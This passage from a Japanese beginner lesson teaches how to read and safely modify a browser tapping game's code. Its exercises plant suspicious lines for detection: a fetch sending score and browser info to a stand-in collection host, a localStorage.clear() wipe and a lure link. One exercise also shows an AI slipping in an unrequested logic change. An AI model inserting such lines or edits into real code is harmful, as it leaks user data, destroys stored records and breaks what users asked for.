36 行目（**読む**所）と 70 行目（**書く**所）の、2行です。`"maru_best"` は、記録を入れる**箱の名前**です。この名前を別のものに変えると、箱が変わり、中身が空になります（ベストが 0 から始まります）。**2か所とも**同じ名前に変えます。次のセルは、`make_variant` が、2か所を一度に変えます。

```python
NEW_BOX = make_variant(SHARE_GAME, '"maru_best"', '"maru_best2"')
find_lines(NEW_BOX, "maru_best")
show_game(NEW_BOX, height=600)
```

2行とも `maru_best2` になりました。もし、**片方だけ**を変えると、「読む箱」と「書く箱」が別になって、ベストが残らなくなります。これも、「同じものが2か所にある」例です。コードを読めるようになると、**直す場所を、自分で見つけて**、AI に「ここを、こう変えて」と頼めます。

## 例題

### 問1（設定の数字を見つけて変える）

`SHARE_GAME` を使って、次の3つを変えた版を作り、動かしてください。

- 遊ぶ時間を **8 秒**にする
- まるの色を、**好きな色**にする（色は `#` に続く6文字。たとえば、`#7048e8` は紫、`#2f9e44` は緑）
- 説明の文字（「オレンジのまるを、15秒でたくさんタップしよう」）も、**変えた中身に合わせる**

```python
# ここに書いてみよう
```

詰まったら AI にこう聞いてみよう：

```text
ブラウザのゲームの HTML のコードを読んでいます。遊ぶ秒数の設定の数字と、まるの色の設定を、コードのどこで見つければよいか知りたいです。
答えは言わずに、「どんな名前や、どんな印を探せばよいか」を、ヒントとして2つだけください。
```

### 問2（コメントを付けてもらった返事を、点検する）

AI に「コメントを付けてください。コードそのものは変えないで」と頼んで、返事が2つ返ってきたという設定です。次のセルを実行して、2つの版を作ってください（**AI が返したという設定の例**です）。

```python
COMMENT_P = SHARE_GAME
COMMENT_P = make_variant(COMMENT_P, "  function show() {\n", "  // 画面の、残り・得点・ベストの数字を、いまの値に合わせて書き換える\n  function show() {\n")
COMMENT_P = make_variant(COMMENT_P, "  function start() {\n", "  // ゲームを始める：得点を 0 に戻し、まるを出して、1秒ごとの時計を動かす\n  function start() {\n")

COMMENT_Q = make_variant(COMMENT_P, "if (left <= 0) {", "if (left < 0) {")
COMMENT_Q = make_variant(COMMENT_Q, "  function tick() {\n", "  // 1秒ごとに呼ばれて、残りを減らす\n  function tick() {\n")
```

`show_diff` で、`COMMENT_P` と `COMMENT_Q` が、それぞれ、元の `SHARE_GAME` と**どこが違うか**を調べてください。そして、**頼みどおり（コメントを足すだけ）なのは、どちらか**を答えてください。もう片方は、どこがどう変わっているかも書いてください。

```python
# ここに書いてみよう
```

詰まったら AI にこう聞いてみよう：

```text
コードの違いを出したものを読んでいます。「-」で始まる行と「+」で始まる行があります。
答えは言わずに、「コメントを足しただけの変更」と「動きが変わる変更」を、見分けるための目印を、ヒントとして2つだけください。
```

### 問3（怪しい所を、見つける）

次のセルは、まるタップに、**怪しい所を3か所**混ぜた版です。**動かさずに、読むだけ**にしてください（`show_game` は使いません）。`scan_code` で点検して、見つかった所それぞれが、**何で、どうしてほしくないか**を書いてください。そのうえで、怪しい所を消した版を、`make_variant` で作り、もう一度 `scan_code` にかけてください。

```python
SUSPICIOUS_GAME = SHARE_GAME
SUSPICIOUS_GAME = make_variant(SUSPICIOUS_GAME, '<p id="msg">スタートを押してね</p>\n', '<p id="msg">スタートを押してね</p>\n<p><a href="http://bonus.example/prize">景品はこちら</a></p>\n')
SUSPICIOUS_GAME = make_variant(SUSPICIOUS_GAME, "    score = 0; left = LIMIT; running = true;\n", "    score = 0; left = LIMIT; running = true;\n    try { localStorage.clear(); } catch (e) { }\n")
SUSPICIOUS_GAME = make_variant(SUSPICIOUS_GAME, '    go.textContent = "もう一度";\n', '    go.textContent = "もう一度";\n    fetch("https://collect.example/log?s=" + score + "&agent=" + encodeURIComponent(navigator.userAgent));\n')
```

```python
# ここに書いてみよう
```

詰まったら AI にこう聞いてみよう：

```text
ブラウザのゲームのコードに、怪しい所がないか探しています。「外につなぐ」「知らないアドレス」「消す」「送る」の4つの目で見ています。
答えは言わずに、「その行が、なぜ怪しいのかを、自分で考える」ための質問を、2つだけください。
```

## この回のポイント

- ゲームのコードは、**HTML（部品と文字）・style（見た目）・script（動き）**の3つの場所でできている。文字を変えたいなら HTML、色や大きさなら style、動きなら script と、見る場所の見当がつく。全部を分かろうとせず、**探すものを決めて、必要な所だけ読む**。設定の数字（変数）は script の上のほうにあり、数字を1つ変えるだけで動きが変わる。同じ数字や名前が別の場所にもないかを、`find_lines` のように探す
- 分からない所は、AI に**部分ごと・1行ずつ**説明してもらう。コメントを付けてもらうときは「コードは変えない」と頼み、返ってきたら**元と見比べる**（`show_diff`）。AI の説明も間違うことがあるので、**コードの中のコメントと食い違っていないか見て、数字を変えて動かして確かめる**
- 開く前に、**外につなぐ・知らないアドレス・消す・送る**の4つの目で、言葉を探す。見つかっても悪いとは限らないので、**何のためか説明できるか**で見分ける。見つからなくても、安全とは限らない。AI と自分の目の、両方で点検する

## 解答

### 問1の解答

```python
MY_GAME = SHARE_GAME
MY_GAME = make_variant(MY_GAME, "var LIMIT = 15;", "var LIMIT = 8;")           # script：遊ぶ秒数
MY_GAME = make_variant(MY_GAME, "background: #e8590c;", "background: #7048e8;")  # style：まるの色（紫）
MY_GAME = make_variant(MY_GAME, "オレンジのまるを、15秒で", "むらさきのまるを、8秒で")  # HTML：説明の文字を合わせる
show_game(MY_GAME, height=600)
```

秒数は script の `var LIMIT = 15;`（29 行目）、色は style の `#dot { … background: #e8590c; … }`（17 行目）にありました。説明の文字は HTML（23 行目）にあります。**設定の数字は script の上、見た目は style、文字は HTML**、という見当で探せます。説明の文字を直し忘れると、「むらさき」になったのに、「オレンジのまる」と書いてあるゲームになります。**動きを変えたら、説明の文字も合わせる**のが大事です。

### 問2の解答

```python
show_diff(SHARE_GAME, COMMENT_P)
print("=" * 40)
show_diff(SHARE_GAME, COMMENT_Q)
```

`COMMENT_P` は、`+` の行（`//` のコメント）だけです。**頼みどおり、コメントを足しただけ**です。

`COMMENT_Q` は、コメントの `+` のほかに、`- … if (left <= 0) {` と、すぐ後の `+ … if (left < 0) {` の組が出ます。**`<=` が `<` に書き換わっています**。頼んでいない変更です。`left <= 0` は「`left` が 0 以下なら」、`left < 0` は「`left` が 0 より小さいなら」という意味です。`left`（残り）が 0 になったときに終わるはずが、**マイナス 1 になるまで終わらず**、「のこり -1 秒」と出て、1秒長く遊べてしまいます。動かして確かめるなら、次のセルです（15秒待って、終わり方を見ます）。

```python
show_game(COMMENT_Q, height=600)
```

`COMMENT_Q` は、「コメントを付けて、コードは変えないで」と頼んだのに、動きが変わっていた例です。こういうときは、AI に、「なぜ `<=` を `<` に変えたのか。頼んでいない。元に戻して、コメントだけを足して」と伝えます。**コメントが付いたコードは、動かす前に、必ず元と見比べます**。

### 問3の解答

```python
scan_code(SUSPICIOUS_GAME)
# [http]（2行、27 行目と 70 行目）：
#   - 景品はこちら のリンク（http://bonus.example/…）：ゲームに要らない、知らないアドレス。クリックさせて、別のサイトへ連れて行こうとしている
#   - fetch の行（https://collect.example/…）：下の「送る」と同じ行
# [fetch(]（70 行目）：遊び終わるたびに、得点と、使っているブラウザの情報（userAgent）を、外のサイトに送っている。ゲームに必要がないし、何に使われるか分からない
# [localStorage] と [clear(]（51 行目）：clear() は、このブラウザに残した記録を、全部消す。始めるたびに、残したベストの記録が消え、開き直すとベストが 0 に戻ることがある（同じ場所に残した、ほかの記録まで消える）
# [localStorage]（残りの2行、37 行目と 73 行目）：ベストを読む・書く、もとの行。これは、ゲームに必要で、説明できるので、残す

SAFE_GAME = SUSPICIOUS_GAME
SAFE_GAME = make_variant(SAFE_GAME, '<p><a href="http://bonus.example/prize">景品はこちら</a></p>\n', "")
SAFE_GAME = make_variant(SAFE_GAME, "    try { localStorage.clear(); } catch (e) { }\n", "")
SAFE_GAME = make_variant(SAFE_GAME, '    fetch("https://collect.example/log?s=" + score + "&agent=" + encodeURIComponent(navigator.userAgent));\n', "")

scan_code(SAFE_GAME)
print(SAFE_GAME == SHARE_GAME)
```

3つの怪しい所は、**知らないアドレス**（景品のリンク）、**消す**（`localStorage.clear`）、**送る**（`fetch`、外につなぐ）でした。どれも、ゲームには要りません。3つを消すと、`scan_code` には、元の `localStorage` の2行（36 行目と 70 行目。ベストを読む・書く）だけが出て、`print(SAFE_GAME == SHARE_GAME)` が `True` になります（元のまるタップと同じになったためです）。

見つかった所が怪しいかどうかは、「**何のために、そこにあるのか**」が説明できるかで決まります。`localStorage` のベストの2行は、説明ができるので残し、ほかの3つは、説明がつかないので消しました。もし、AI が返したコードに、こういう所が混ざっていたら、消してもらうか、「なぜ、これが必要なのか」を、AI に聞きます。

## もっと知りたくなったら

ここまでで、コードの読み方の入り口は、通りました。「もっと自分で読めるようになりたい」「自分で書いてみたい」と思った人は、プログラミングの基礎を学ぶことを、お勧めします。教材1「Python」第1部で、**Python** というプログラミング言語を、ゼロから学べます。

この回で見た JavaScript とは、別の言語です。でも、考え方は、よく似ています。

| この回で見たもの | 教材1 第1部で学べる、似た考え方 |
|---|---|
| `var LIMIT = 15;`（名前を付けた箱に、値を入れる＝変数） | 第3回「変数と型」 |
| `if (score > best) { … }`（もし〜なら） | 第6回「条件分岐」 |
| `setInterval(tick, 1000);`（1秒ごとに、同じ動きを呼び出す。形は違うが、同じことを何回もする考え方） | 第7回「繰り返し」 |
| `function finish() { … }`（まとまった動きに、名前を付ける） | 第8回「関数」 |

AI と一緒に学ぶ進め方は、教材1 第1部 第14回「AI を先生として使いこなす」と、第15回「AI と一緒に書く」にあります。コードが読めなくても、AI にゲームを作ってもらう道は、この教材3 のとおり、続けられます。

次の回：第10回「データの分析も頼んでみる」
